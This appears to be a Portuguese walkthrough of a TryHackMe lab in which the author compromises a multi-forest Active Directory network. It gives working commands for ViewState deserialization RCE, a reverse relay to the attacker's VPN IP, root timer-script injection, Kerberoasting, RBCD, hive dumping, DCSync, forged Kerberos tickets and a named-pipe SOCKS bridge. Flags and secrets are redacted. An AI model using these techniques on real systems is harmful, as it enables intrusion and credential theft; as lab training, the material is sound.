# Side Quest 10: The Scaling of Mt. Ransummit

Guia da [Side Quest 10: The Scaling of Mt. Ransummit](https://tryhackme.com/room/sq10-the-scaling-of-mt-ransummit-3d4r), do Advent of Cyber 2026. A sala apresenta uma rede com múltiplas fronteiras. Use uma Kali local conectada ao perfil VPN fornecido pela própria rede. O gateway VPN está fora do escopo; concentre a enumeração nos alvos indicados pela sala. Endereços, tokens e chaves abaixo devem ser extraídos da sua instância. As flags completas ficam fora do guia público.

Na versão da sala concluída neste guia, o texto narrativo mencionava 13 flags, mas a interface apresentava oito perguntas. As oito respostas corretas concluíram a sala em 100% e renderam 120 pontos.

Ferramentas usadas: `curl`, Python 3 com `requests`, Mono e `ysoserial.net`, OpenSSH, `socat`, Impacket, `hashcat`, `smbclient`, `proxychains4`, `gcore`, SQL Server e Group Policy. Mantenha chaves SSH, tickets Kerberos, hashes e hives fora da árvore do repositório, em arquivos locais `0600`.

## Preparação: localizar `stream-web`

Inicie a rede pela interface da sala e baixe o perfil VPN específico quando a implantação terminar. Identifique o CIDR da rede-alvo em `ip route show dev tun0`; não inclua o gateway VPN no escopo da varredura. Enumere as portas web nesse CIDR e confira o cabeçalho ou o conteúdo dos serviços encontrados. Na instância analisada, `stream-web` era o servidor IIS/ASP.NET que servia `Default.aspx`.

```bash
ip route show dev tun0
nmap -Pn -sT -p 80,443 --open <CIDR_DA_REDE_ALVO>
export STREAM_WEB='http://IP_STREAM_WEB'
curl -fsS "$STREAM_WEB/Default.aspx" -o stream-home.html
```

## Tarefa 1, pergunta 1 - The Stream's Public Face (stream-web)

O parâmetro `file` do endpoint de download aceita `../`, alcançando arquivos fora do diretório previsto. Use o caminho relativo para ler a primeira prova em `App_Data/flag.txt`:

```bash
curl -fsSG --data-urlencode 'file=../App_Data/flag.txt' \
  "$STREAM_WEB/Download.aspx"
```

Resposta: `THM{th3...}`

O mesmo problema permite ler `web.config`. Salve o arquivo localmente com permissões restritas, pois ele contém material de autenticação:

```bash
umask 077
curl -fsSG --data-urlencode 'file=../web.config' \
  "$STREAM_WEB/Download.aspx" -o stream-web.config
```

No XML, procure o endereço interno de `DataBus`, o token de serviço e a seção `machineKey`. Esses valores são necessários nas próximas etapas; não copie seus valores específicos para um guia público.

## Preparação: usar a chave estática do ViewState

O `machineKey` exposto em `web.config` assina o ViewState do ASP.NET. A página inicial fornece `__VIEWSTATEGENERATOR` e `__EVENTVALIDATION`. A assinatura observada é HMAC-SHA1 sobre os bytes do objeto LosFormatter concatenados com o gerador de quatro bytes em ordem *little-endian*. O ViewState enviado no formulário é o Base64 do objeto seguido do MAC.

Gere um payload LosFormatter com uma ferramenta de desserialização .NET, assine-o com a `validationKey` da sua instância e envie `__VIEWSTATE`, `__VIEWSTATEGENERATOR` e `__EVENTVALIDATION` para `POST /Default.aspx`. Primeiro use um comando de verificação inofensivo, como `whoami`, e confirme o resultado antes de prosseguir. Na instância analisada, o processo executou como `iis apppool\cyphercreekstream`.

O [script de ViewState](scripts/sq10_viewstate_exec.py) lê a chave da instância a cada chamada e recebe o endereço do alvo e o caminho do `ysoserial.exe` por variáveis de ambiente. Não copie a chave, o token de serviço ou os arquivos temporários para o repositório. Um teste inicial:

```bash
export SQ10_STREAM_WEB='http://<IP_STREAM_WEB>'
export SQ10_YSOSERIAL='<CAMINHO_YSOSERIAL_EXE>'
python3 scripts/sq10_viewstate_exec.py 'whoami'
```

O POST pode responder HTTP 500 mesmo quando a execução funcionou; confirme `OUTPUT=200` e o resultado de `whoami` obtido pelo endpoint de download.

## Tarefa 1, pergunta 2 - The Midnight Sweep (stream-broker)

O `web.config` aponta o `DataBus` para um serviço interno que a Kali não alcança diretamente. A partir da execução obtida no `stream-web`, consulte `GET /api/queues` para enumerar as filas e `GET /api/peek?queue=gw.provision` para ler a mensagem retida de provisionamento. **Essas duas leituras funcionaram sem o token de serviço**; o token do XML não é necessário nesta etapa. A mensagem de `gw.provision` entrega o IP do `creek-gw`, a conta `svc-databus` e sua chave SSH atual. Salve a chave localmente com permissão `0600` e não inclua o valor no guia.

No PowerShell do `stream-web`, usando o endpoint extraído da configuração:

```powershell
$base = '<DATABUS_ENDPOINT_DO_WEB_CONFIG>'
(Invoke-WebRequest -UseBasicParsing -Uri "$base/api/queues").Content
(Invoke-WebRequest -UseBasicParsing -Uri "$base/api/peek?queue=gw.provision").Content
```

As filas `gw.provision.bak` e `gw.deploy` trazem chaves diferentes: a primeira foi rotacionada; a segunda pertence a outra conta. Use a chave atual indicada em `gw.provision`. Reconsulte `/api/queues` antes de prosseguir: na rede analisada, `broker.identity` apareceu depois que a rede foi renovada por necessidade de tempo, sem ação específica nesse serviço. Não é preciso renovar a rede para forçar essa fila; use a lista realmente publicada na sua instância. `GET /api/peek?queue=broker.identity` retornou um marcador de autoatestação do `stream-broker`, publicado a partir de `/root/flag.txt`; esse `marker` é a resposta para **The Midnight Sweep**.

```powershell
(Invoke-WebRequest -UseBasicParsing -Uri "$base/api/peek?queue=broker.identity").Content
```

Resposta: `THM{m1d...}`

## Tarefa 1, pergunta 3 - Where the stream leaves the town (creek-gw)

O SSH do gateway é acessível do `stream-web`, mas filtrado para a Kali. A partir do controle do servidor web, crie um relay TCP reverso da porta SSH do `creek-gw` para uma porta local da Kali. O [cliente PowerShell](scripts/sq10_reverse_client.ps1) em `stream-web` abre uma conexão para o IP VPN da Kali, outra para `creek-gw:22` e copia os fluxos nas duas direções com `CopyToAsync`. O [servidor Python](scripts/sq10_reverse_server.py) na Kali emparelha essa conexão reversa com uma porta SSH local. O [lançador](scripts/sq10_reverse_launch.py) entrega o cliente pelo ViewState. Configure o IP da interface VPN da Kali e os IPs descobertos nesta instância:

```bash
export SQ10_VPN_IP='<IP_VPN_KALI>'
export SQ10_STREAM_WEB_IP='<IP_STREAM_WEB>'
export SQ10_REVERSE_PORT=45679
export SQ10_LOCAL_PORT=2200
python3 scripts/sq10_reverse_server.py
# Em outro terminal, com SQ10_STREAM_WEB e SQ10_YSOSERIAL já definidos:
python3 scripts/sq10_reverse_launch.py \
  --kali-vpn-ip "$SQ10_VPN_IP" --gateway-ip '<IP_CREEK_GW>' \
  --reverse-port "$SQ10_REVERSE_PORT"
```

Teste o banner SSH na porta local antes de usar a chave e conecte-se como `svc-databus` pelo relay. O cliente PowerShell mantém a conexão em loop; inicie outro processo do lançador quando precisar de uma sessão SSH simultânea. Guarde os PIDs e caminhos dos scripts remotos para encerrá-los e removê-los ao terminar o laboratório, inclusive `C:\Windows\Temp\sq10_reverse_relay.log`.

No gateway, confira as permissões de `/opt/databus/bin/spool-maint.sh` e a configuração de `databus-maint.service`/timer. A conta `svc-databus` consegue alterar o script que o timer executa como root. Faça uma cópia do original e registre seu SHA-256. Insira temporariamente, **antes do `exit 0`**, uma ação que leia `/root/flag.txt` para um arquivo acessível ao usuário. Espere a execução do timer, leia a prova, restaure o script original e confirme que o SHA-256 voltou ao valor inicial. O intervalo observado do timer foi de aproximadamente dois minutos. A flag do gateway é diferente do marcador da fila `broker.identity`.

Um modo de fazer a alteração sem trocar o inode nem os metadados do script é gravar seu conteúdo por `r+` e restaurá-lo da cópia pelo mesmo método. O marcador de saída abaixo fica apenas no laboratório:

```bash
umask 077
script=/opt/databus/bin/spool-maint.sh
cp "$script" /tmp/sq10-spool-maint.original
sha256sum "$script" /tmp/sq10-spool-maint.original
python3 - <<'PY'
from pathlib import Path
p = Path('/opt/databus/bin/spool-maint.sh')
original = p.read_text()
assert original.count('exit 0') == 1
injected = original.replace('exit 0',
    'install -m 0600 -o svc-databus '
    '/root/flag.txt /tmp/sq10-gateway-flag.txt\nexit 0')
with p.open('r+') as f:
    f.write(injected)
    f.truncate()
PY
systemctl list-timers --all | grep databus
# Após o timer executar:
cat /tmp/sq10-gateway-flag.txt
python3 - <<'PY'
from pathlib import Path
p = Path('/opt/databus/bin/spool-maint.sh')
with p.open('r+') as f:
    f.write(Path('/tmp/sq10-spool-maint.original').read_text())
    f.truncate()
PY
sha256sum "$script" /tmp/sq10-spool-maint.original
rm -f /tmp/sq10-gateway-flag.txt /tmp/sq10-spool-maint.original
```

Confira o destino escrito no script e o usuário efetivo do timer antes de aplicá-lo. Se o arquivo não tiver um único `exit 0`, adapte a inserção ao conteúdo observado; o `assert` evita sobrescrever uma versão inesperada.

Resposta: `THM{d4t...}`

## Preparação: continuar para a rede interna

O DNS e a enumeração da rede a partir do gateway identificaram `creek-fs`, `DC-CREEK` e `DC-CYPHER`. Anote os IPs obtidos na sua instância. `DC-CREEK` pertence ao domínio filho; `DC-CYPHER`, ao domínio pai; a cadeia prossegue por uma relação de confiança com `RANSOMMIT`.

O arquivo `/etc/sssd/sssd.conf` do gateway revela uma conta de serviço para consultas LDAP. Repita a técnica temporária do timer com uma ação que extraia apenas `ldap_default_authtok`, grave-a em arquivo temporário de propriedade de `svc-databus` e modo `0600`, e restaure o script imediatamente após a execução. Remova esse arquivo do gateway depois de copiá-lo para uma pasta `0700` na Kali. Não inclua a senha em comandos persistidos no histórico, capturas de tela ou repositórios. Uma quebra de linha ao final do arquivo torna o bind LDAP inválido; remova-a antes da autenticação. A enumeração de usuários, grupos, SPNs e ACLs do domínio filho apontou `svc-bkpexec` como conta com SPN e permissão `WRITE_PROP` no objeto de computador `CREEK-FS$`.

## Tarefa 1, pergunta 4 - The Town's Records (creek-fs)

Encaminhe Kerberos, LDAP e SMB do `DC-CREEK` pela sessão SSH do gateway. A porta 445 local é necessária para a operação SAMR do Impacket; neste laboratório, o EPM na porta 135 não estava encaminhado e exigiu o ajuste descrito abaixo. Mantenha os túneis em execução durante toda a etapa.

```bash
ssh -fN -o ExitOnForwardFailure=yes -i <CHAVE_SVC_DATABUS> -p <PORTA_RELAY> \
  -L 127.0.0.1:88:<DC_CREEK>:88 \
  -L 127.0.0.1:389:<DC_CREEK>:389 \
  -L 127.0.0.1:2445:<DC_CREEK>:445 \
  svc-databus@127.0.0.1
sudo -v
sudo socat TCP-LISTEN:445,bind=127.0.0.1,reuseaddr,fork TCP:127.0.0.1:2445 &
```

`ssh -fN` deixa o túnel em segundo plano; `socat` também precisa continuar enquanto o Impacket usa SAMR. Em distribuições que permitem portas privilegiadas ao usuário comum, `sudo` pode ser dispensado. Registre os PIDs para encerrar ambos ao fim.

Solicite o ticket de serviço de `svc-bkpexec` e teste a recuperação da senha com o modo Kerberos 5 TGS-REP etype 23 (`13100`) do hashcat. Mantenha o hash, a lista de palavras e a senha em arquivos locais com permissões restritas.

```bash
umask 077
sssd_pass=$(tr -d '\r\n' < <ARQUIVO_SENHA_SSSD_0600>)
impacket-GetUserSPNs "CREEK.CYPHER.LOCAL/svc-sssd:$sssd_pass" \
  -dc-ip 127.0.0.1 -request-user svc-bkpexec -outputfile <TGS_HASH>
unset sssd_pass
hashcat -m 13100 -a 0 <TGS_HASH> <WORDLIST> \
  --outfile-format=2 -o <ARQUIVO_SENHA>
```

Confirme que `ms-DS-MachineAccountQuota` permite criar uma conta temporária e que o atributo `msDS-AllowedToActOnBehalfOfOtherIdentity` de `CREEK-FS$` está vazio antes de alterá-lo. Crie uma conta de computador temporária, escreva nela a delegação baseada em recursos e peça um ticket CIFS para `Administrator`.

```bash
umask 077
openssl rand -base64 24 > ./sq10_machine_pass
python3 scripts/sq10_addcomputer_samr.py \
  --domain CREEK.CYPHER.LOCAL --netbios CREEK --user svc-bkpexec \
  --password-file <ARQUIVO_SENHA_BKPEXEC> \
  --computer-name 'SQ10RB$' --computer-pass-file ./sq10_machine_pass \
  --dc-ip 127.0.0.1
bkpexec_pass=$(cat <ARQUIVO_SENHA_BKPEXEC>)
machine_pass=$(cat ./sq10_machine_pass)
impacket-rbcd "CREEK.CYPHER.LOCAL/svc-bkpexec:$bkpexec_pass" \
  -delegate-to 'CREEK-FS$' -delegate-from 'SQ10RB$' \
  -action write -dc-ip 127.0.0.1
impacket-getST "CREEK.CYPHER.LOCAL/SQ10RB\$:$machine_pass" \
  -spn cifs/creek-fs.creek.cypher.local -impersonate Administrator \
  -dc-ip 127.0.0.1
unset bkpexec_pass machine_pass
```

O [wrapper SAMR](scripts/sq10_addcomputer_samr.py) substitui a consulta ao EPM/135 por `ncacn_np:127.0.0.1[\pipe\samr]` e chama o `addcomputer.py` do Impacket via `runpy`, lendo as senhas dos dois arquivos `0600`. Em uma rota direta para o controlador, o `impacket-addcomputer` normal também funciona. A expansão das variáveis nos dois comandos seguintes evita digitar as senhas no histórico do shell; os processos ainda as recebem como argumentos durante a execução, então use apenas a Kali de laboratório.

Abra um túnel separado até `creek-fs:445` pela mesma conta do gateway, usando outra porta local, e leia a flag no perfil de Administrator com o ticket obtido. Esse SSH consome outra conexão do relay reverso; se necessário, inicie outro cliente no `stream-web`. Ajuste o caminho do cache conforme o diretório em que `getST` foi executado.

```bash
ssh -fN -o ExitOnForwardFailure=yes -i <CHAVE_SVC_DATABUS> -p <PORTA_RELAY> \
  -L 127.0.0.1:1445:<IP_CREEK_FS>:445 svc-databus@127.0.0.1
export KRB5CCNAME="$PWD/Administrator@cifs_creek-fs.creek.cypher.local@CREEK.CYPHER.LOCAL.ccache"
smbclient --use-kerberos=required -p 1445 -I 127.0.0.1 \
  '//creek-fs.creek.cypher.local/C$'
# Dentro do smbclient: cd Users/Administrator/Desktop; get flag.txt
```

Leia o `flag.txt` baixado do perfil de Administrator para obter a resposta desta pergunta:

```bash
cat ./flag.txt
```

Resposta: `THM{rbc...}`

Depois de preservar qualquer segredo de máquina necessário à etapa seguinte, remova a delegação com `impacket-rbcd -action flush`. O atributo RBCD estava vazio antes da alteração nesta instância; se houver um valor original na sua, faça backup e restaure-o em vez de usar `flush`. A tentativa de excluir `SQ10RB$` com `svc-bkpexec` foi negada porque o criador não recebeu `DELETE` no objeto. Anote o nome e SID da conta temporária para removê-la quando obtiver privilégio administrativo no domínio filho.

## Tarefa 1, pergunta 5 - The Town's Keeper (DC-CREEK)

A conta de computador `CREEK-FS$` pertence ao grupo `Backup Operators` no domínio filho. Com o ticket CIFS de Administrator no servidor de arquivos, é possível salvar cópias temporárias dos hives `SYSTEM` e `SECURITY` pelo serviço Remote Registry. O `secretsdump` remoto travou na leitura de LSA nesta execução; salvar os hives e analisá-los **offline** funcionou. O Impacket espera SMB na porta 445 local, então encaminhe a porta do túnel SMB do FS para outro endereço de loopback:

```bash
sudo -v
sudo socat TCP-LISTEN:445,bind=127.0.0.2,reuseaddr,fork TCP:127.0.0.1:1445 &
export KRB5CCNAME=<CACHE_CIFS_ADMINISTRATOR_FS>
impacket-reg -k -no-pass -target-ip 127.0.0.2 \
  creek.cypher.local/Administrator@creek-fs.creek.cypher.local \
  save -keyName 'HKLM\SYSTEM' -o 'C:\Windows\Temp'
impacket-reg -k -no-pass -target-ip 127.0.0.2 \
  creek.cypher.local/Administrator@creek-fs.creek.cypher.local \
  save -keyName 'HKLM\SECURITY' -o 'C:\Windows\Temp'
smbclient --use-kerberos=required -p 1445 -I 127.0.0.1 \
  '//creek-fs.creek.cypher.local/C$' \
  -c 'get Windows/Temp/SYSTEM.save ./fs_SYSTEM.save; get Windows/Temp/SECURITY.save ./fs_SECURITY.save'
impacket-secretsdump -system ./fs_SYSTEM.save -security ./fs_SECURITY.save LOCAL
```

Guarde apenas o NT hash da entrada `$MACHINE.ACC` de `CREEK-FS$` em um arquivo local `0600`. Depois de extraí-lo, exclua as cópias `SYSTEM.save` e `SECURITY.save` do servidor de arquivos. A autenticação SMB como conta de máquina com esse hash permitiu usar o compartilhamento administrativo do `DC-CREEK`. No arquivo de autenticação do Samba, use `username = CREEK-FS$`, `domain = CREEK` e `password = <NT_HASH>`, com permissão `0600`.

```bash
smbclient --pw-nt-hash -A <AUTH_FILE_0600> -p <PORTA_SMB_DC_CREEK> \
  -I 127.0.0.1 '//dc-creek.creek.cypher.local/C$' \
  -c 'backup on; get Users/Administrator/Desktop/flag.txt ./flag-dc-creek.txt'
```

O modo `backup on` é necessário para ler o arquivo com o privilégio de backup da conta. A prova do controlador filho foi obtida diretamente de `Users/Administrator/Desktop/flag.txt`.

```bash
cat ./flag-dc-creek.txt
```

Resposta: `THM{ch1...}`

## Preparação: recuperar a chave do domínio filho

O mesmo privilégio de backup de `CREEK-FS$` permite salvar `SYSTEM` e `SECURITY` do `DC-CREEK`. Repita `impacket-reg save` usando o NT hash da conta do servidor de arquivos e `-target-ip` apontando ao loopback que encaminha para o controlador. Baixe os dois arquivos de `C:\Windows\Temp` pelo compartilhamento `C$` com `backup on` e analise-os offline:

```bash
impacket-reg -hashes ':<NT_HASH_CREEK_FS>' -target-ip 127.0.0.1 \
  'creek.cypher.local/CREEK-FS$@dc-creek.creek.cypher.local' \
  save -keyName 'HKLM\SYSTEM' -o 'C:\Windows\Temp'
# Repita com HKLM\SECURITY.
smbclient --pw-nt-hash -A <AUTH_CREEK_FS_0600> -p <PORTA_SMB_DC_CREEK> \
  -I 127.0.0.1 '//dc-creek.creek.cypher.local/C$' \
  -c 'backup on; get Windows/Temp/SYSTEM.save ./dc_SYSTEM.save; get Windows/Temp/SECURITY.save ./dc_SECURITY.save'
impacket-secretsdump -system ./dc_SYSTEM.save -security ./dc_SECURITY.save LOCAL
```

A entrada `$MACHINE.ACC` agora corresponde a `DC-CREEK$`. Guarde apenas seu NT hash em arquivo restrito e apague os exports do controlador. Uma conta de controlador pode consultar os segredos do próprio domínio pelo protocolo DRSUAPI. Como esse RPC usa a porta 135 e uma porta dinâmica, crie um SOCKS pelo SSH do gateway e configure `proxychains4`:

```bash
ssh -fN -o ExitOnForwardFailure=yes -i <CHAVE_SVC_DATABUS> -p <PORTA_RELAY> \
  -D 127.0.0.1:1082 svc-databus@127.0.0.1
```

```text
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1082
```

```bash
proxychains4 -q -f <PROXYCHAINS_CONFIG> \
  impacket-secretsdump -hashes ':<NT_HASH_DC_CREEK>' \
  -target-ip <IP_DC_CREEK> -dc-ip <IP_DC_CREEK> \
  -just-dc-user 'CREEK\krbtgt' \
  'creek.cypher.local/DC-CREEK$@dc-creek.creek.cypher.local'
```

Este comando devolveu o hash de `krbtgt` do domínio filho. Gere os argumentos sensíveis a partir de arquivos `0600`, em vez de digitá-los diretamente no histórico. Apague os hives locais e os tickets temporários ao terminar a análise.

Com o hash de `krbtgt`, um ticket temporário de Administrator do domínio filho também permite concluir a limpeza da conta `SQ10RB$`, que `svc-bkpexec` não podia excluir. A operação foi feita por SAMR através do SOCKS e confirmou `Successfully deleted SQ10RB$`; o atributo RBCD já havia sido restaurado ao valor vazio. Não mantenha tickets forjados além do laboratório.

## Tarefa 1, pergunta 6 - The Town's Crown (DC-CYPHER)

O domínio filho `creek.cypher.local` confia em `cypher.local` dentro da mesma floresta. Descubra os SIDs dos dois domínios na sua instância; o RID `519` no domínio pai identifica `Enterprise Admins`. Com o hash de `krbtgt` do filho, o [script de ticket](scripts/sq10_forge_ticket.py) cria um TGT temporário de Administrator do filho com o SID adicional do grupo do pai. O script lê o hash de um arquivo `0600` e não o imprime.

```bash
python3 scripts/sq10_forge_ticket.py \
  --krbtgt-hash-file <ARQUIVO_HASH_KRBTGT_FILHO> \
  --child-sid '<SID_DOMINIO_FILHO>' --parent-sid '<SID_DOMINIO_PAI>' \
  --child-domain creek.cypher.local --output-dir ./tickets
export KRB5CCNAME="$PWD/tickets/Administrator.ccache"
```

Encaminhe pelo SOCKS as portas necessárias dos controladores filho e pai. Na Kali, configure `proxychains4` com `socks5 127.0.0.1 1082` e use o [wrapper DNS](scripts/sq10_dns_wrapper.py) para mapear os nomes dos dois domínios aos IPs internos apenas no processo do Impacket. O mapa da instância analisada usou o domínio filho e seu DC em `.30` e o pai e seu DC em `.31`; refaça a descoberta. Peça o ticket CIFS do controlador pai via referral Kerberos:

```bash
export SQ10_DNS_MAP='creek.cypher.local=<IP_DC_CREEK>,dc-creek.creek.cypher.local=<IP_DC_CREEK>,cypher.local=<IP_DC_CYPHER>,dc-cypher.cypher.local=<IP_DC_CYPHER>'
proxychains4 -q -f <PROXYCHAINS_CONFIG> python3 scripts/sq10_dns_wrapper.py \
  /usr/share/doc/python3-impacket/examples/getST.py -k -no-pass \
  -spn cifs/DC-CYPHER.cypher.local creek.cypher.local/Administrator
```

O ticket resultante `Administrator@cifs_DC-CYPHER.cypher.local@CYPHER.LOCAL.ccache` permitiu autenticação no compartilhamento administrativo e execução remota como SYSTEM. Use-o para ler `C:\Users\Administrator\Desktop\flag.txt` no `DC-CYPHER`; não inclua a resposta integral no guia público. O `psexec` do Impacket pode emitir `STATUS_PIPE_BROKEN` na saída depois que a leitura foi concluída, mesmo quando removeu o serviço e o executável temporários.

```bash
export KRB5CCNAME="$PWD/Administrator@cifs_DC-CYPHER.cypher.local@CYPHER.LOCAL.ccache"
proxychains4 -q -f <PROXYCHAINS_GATEWAY_1082> \
  python3 scripts/sq10_dns_wrapper.py \
  /usr/share/doc/python3-impacket/examples/psexec.py -k -no-pass \
  -target-ip <IP_DC_CYPHER> \
  'cypher.local/Administrator@DC-CYPHER.cypher.local'
# No shell remoto: type C:\Users\Administrator\Desktop\flag.txt
```

Resposta: `THM{3xt...}`

Para solicitar tickets na floresta `RANSOMMIT`, obtenha antes um **TGT nativo do domínio pai**. O TGT do filho com ExtraSID serviu para entrar no pai, mas seu cache CIFS não é um TGT reutilizável para os serviços da outra floresta. Com o ticket CIFS administrativo do pai, faça um DCSync pontual de `CYPHER\krbtgt` e guarde a saída em arquivo privado:

```bash
umask 077
export KRB5CCNAME='<CACHE_CIFS_DC_CYPHER>'
proxychains4 -q -f <PROXYCHAINS_GATEWAY_1082> \
  python3 scripts/sq10_dns_wrapper.py \
  /usr/share/doc/python3-impacket/examples/secretsdump.py \
  -k -no-pass -dc-ip <IP_DC_CYPHER> -target-ip <IP_DC_CYPHER> \
  -just-dc-user 'CYPHER\krbtgt' -just-dc-ntlm \
  -outputfile <PREFIXO_PRIVADO> \
  'creek.cypher.local/Administrator@DC-CYPHER.cypher.local'
```

Extraia somente o NT hash de `krbtgt` do arquivo criado e gere o TGT nativo com o SID do domínio pai já identificado. Faça isso em uma pasta `0700` e não imprima o hash:

```bash
parent_hash=$(cat <ARQUIVO_HASH_KRBTGT_PAI_0600>)
impacket-ticketer -nthash "$parent_hash" -domain-sid '<SID_DOMINIO_PAI>' \
  -domain cypher.local Administrator
unset parent_hash
chmod 600 Administrator.ccache
export KRB5CCNAME="$PWD/Administrator.ccache"
```

## Preparação: chegar à floresta SUMMIT

O `DC-CYPHER` possui uma confiança florestal bidirecional com `ransommit.summit`. O controlador final `SUMMIT-DC` era alcançável **a partir do DC-CYPHER**, mas não da Kali nem do `creek-gw`. A confiança permitiu consultar LDAP e `SYSVOL` do SUMMIT usando a identidade do controlador pai, porém não deu acesso a `C$`. Os grupos administrativos do SUMMIT não continham membros da floresta CYPHER; portanto, era necessário encontrar uma permissão ou credencial própria da floresta final.

As portas altas abertas temporariamente por `netsh interface portproxy` no `DC-CYPHER` não atravessaram a ACL entre camadas e foram removidas junto à regra de firewall. A porta 80 livre também ficou bloqueada. Para permitir ferramentas da Kali sem alterar os serviços de rede existentes, criamos um relay sobre um **named pipe SMB** no compartilhamento `IPC$` já acessível do `DC-CYPHER`. O [servidor PowerShell](scripts/sq10_pipe_bridge_parent.ps1) temporário no controlador liga cada conexão do pipe a um destino permitido na sub-rede interna; o [cliente Python](scripts/sq10_pipe_bridge_kali.py) autenticado por Kerberos no `IPC$` expõe SOCKS local na Kali. O teste confirmou conexões Kali → `SUMMIT-DC` nas portas 88, 389 e 445.

Os scripts públicos da ponte recebem o nome do pipe, o CIDR permitido e o endereço do pivô como parâmetros. Confira esses valores na sua instância antes de usar. O [uploader SMB](scripts/sq10_pipe_bridge_upload.py) envia o [servidor PowerShell](scripts/sq10_pipe_bridge_parent.ps1) ao controlador. Uma sequência reproduzível é:

```bash
# Kali: use o ticket CIFS do DC-CYPHER e o SOCKS externo 1082 do gateway.
export KRB5CCNAME='<CACHE_CIFS_DC_CYPHER>'
proxychains4 -q -f <PROXYCHAINS_GATEWAY_1082> \
  python3 scripts/sq10_pipe_bridge_upload.py \
  --parent-ip '<IP_DC_CYPHER>' --parent-name 'DC-CYPHER.cypher.local' \
  --username Administrator --domain CREEK.CYPHER.LOCAL \
  --source scripts/sq10_pipe_bridge_parent.ps1 \
  --remote-path 'Temp\sq10_pipe_bridge_parent.ps1'
```

No `DC-CYPHER`, em uma sessão PowerShell SYSTEM obtida com o ticket CIFS, inicie o servidor e anote o PID retornado:

```powershell
$bridge = Start-Process -FilePath powershell.exe -WindowStyle Hidden -PassThru `
  -ArgumentList '-NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\sq10_pipe_bridge_parent.ps1 -PipeName SQ10BRIDGE -AllowedCidr <CIDR_REDE_INTERNA>'
$bridge.Id
```

```bash
# Kali: use os mesmos nome de pipe e pivô configurados no servidor.
export KRB5CCNAME='<CACHE_CIFS_DC_CYPHER>'
proxychains4 -q -f <PROXYCHAINS_GATEWAY_1082> \
  python3 scripts/sq10_pipe_bridge_kali.py \
  --parent-ip '<IP_DC_CYPHER>' --parent-name 'DC-CYPHER.cypher.local' \
  --username Administrator --domain CREEK.CYPHER.LOCAL \
  --pipe-name SQ10BRIDGE --socks 1083
```

Para as ferramentas que precisam alcançar a floresta final, use outro arquivo `proxychains4` com `socks5 127.0.0.1 1083`. Aumente os tempos de conexão e leitura para a latência das pontes encadeadas:

```bash
install -d -m 700 ./sq10-private
cat > ./sq10-private/proxychains-summit.conf <<'EOF'
strict_chain
proxy_dns
tcp_connect_time_out 60000
tcp_read_time_out 120000
[ProxyList]
socks5 127.0.0.1 1083
EOF
```

Substitua `<PROXYCHAINS_SUMMIT_1083>` abaixo pelo caminho absoluto desse arquivo. Ao terminar, encerre o cliente local; no controlador, confirme que o PID anotado corresponde ao script `sq10_pipe_bridge_parent.ps1`, encerre-o e remova apenas esse arquivo temporário.

Pelo LDAP do SUMMIT, enumere computadores, contas com SPN, grupos e seus membros. `G-ShardCustodians` contém cinco custodiantes, coerentes com as cinco partes da chave citadas na sala. `G-VaultKeepers` e `G-WalletOps` são relevantes para o cofre e a carteira. A conta de serviço SQL possui SPN `MSSQLSvc/summit-sql...:1433`; um TGS etype 23 pôde ser solicitado por Kerberos através da confiança e do relay. Para isso, use o **TGT nativo do pai** criado acima, o SOCKS interno da ponte e o mapa DNS atualizado com `ransommit.summit` e `SUMMIT-DC.ransommit.summit`:

```bash
export SQ10_DNS_MAP="$SQ10_DNS_MAP,ransommit.summit=<IP_SUMMIT_DC>,summit-dc.ransommit.summit=<IP_SUMMIT_DC>"
proxychains4 -q -f <PROXYCHAINS_SUMMIT_1083> \
  python3 scripts/sq10_dns_wrapper.py \
  /usr/share/doc/python3-impacket/examples/GetUserSPNs.py \
  -k -no-pass -target-domain ransommit.summit \
  -dc-ip <IP_SUMMIT_DC> -dc-host SUMMIT-DC.ransommit.summit \
  -request-user svc_sqlsummit -outputfile <TGS_SQLSUMMIT_0600> \
  cypher.local/Administrator
```

`rockyou` e uma lista ampla de termos do cenário falharam. Um segredo recuperado antes no domínio CREEK sugeriu testar palavras sazonais e temáticas seguidas de quatro dígitos e um símbolo. Comece com anos próximos aos do evento; o exemplo abaixo inclui as estações e símbolos comuns, sem publicar a senha:

```bash
umask 077
python3 - <<'PY' > /tmp/sq10_summit_candidates.txt
roots = ('Spring', 'Summer', 'Autumn', 'Winter', 'Summit', 'Wallet', 'Ledger')
for root in roots:
    for spelling in (root, root.lower(), root.upper()):
        for number in range(2019, 2031):
            for suffix in ('', '!', '@', '#'):
                print(f'{spelling}{number:04d}{suffix}')
PY
hashcat -m 13100 -a 0 --potfile-disable --outfile-format=2 \
  <TGS_SQLSUMMIT_0600> /tmp/sq10_summit_candidates.txt \
  -o <ARQUIVO_SENHA_SQLSUMMIT_0600>
```

Se a primeira faixa não recuperar a senha, amplie `range(2019, 2031)` para `range(10000)` e execute o teste offline de novo. Não use a lista como spray contra serviços.

Valide a senha recuperada com um bind LDAP e uma autenticação SMB no SUMMIT antes de seguir. Guarde o TGS, a lista e a senha somente em arquivos privados temporários; o guia não publica nenhum desses valores.

## Tarefa 1, pergunta 7 - Andy I. Tibet's Office (SUMMIT-DC)

O controlador `SUMMIT-DC` hospeda a CA `Ransommit-Summit-RootCA`. A enumeração da CA e do template `Machine` apontou para a cadeia [Certighost (CVE-2026-54121)](https://github.com/aniqfakhrul/CVE-2026-54121): um computador que controlamos envia um pedido de certificado com um endereço de retorno escolhido e faz a CA consultar os serviços SMB e LDAP desse endereço. A prova de conceito devolve a identidade do controlador, obtém um certificado `.pfx` e usa PKINIT para criar o cache Kerberos `.ccache`. Confira a configuração da CA e o template na sua instância antes de reproduzir o procedimento.

A CA conseguia retornar a `DC-CYPHER`, mas não à Kali pela VPN. Por isso, o listener temporário da prova de conceito rodou **no controlador pai**, com as portas TCP 445 e 389 livres durante uma janela curta. Esse passo interrompe serviços centrais do controlador por alguns segundos. Use os scripts `SQ10-Recover-ParentDC.ps1`, `SQ10-Run-Parent-PoC.ps1`, `SQ10-Arm-Parent-PoC.ps1` e `SQ10-Parent-Setup.ps1` do material desta sala: eles registram o estado original, armam uma tarefa de recuperação independente, executam a prova de conceito uma vez e restauram os serviços mesmo se o teste falhar. Verifique o estado e o log de recuperação antes de continuar. Não execute o listener manualmente sem a recuperação armada.

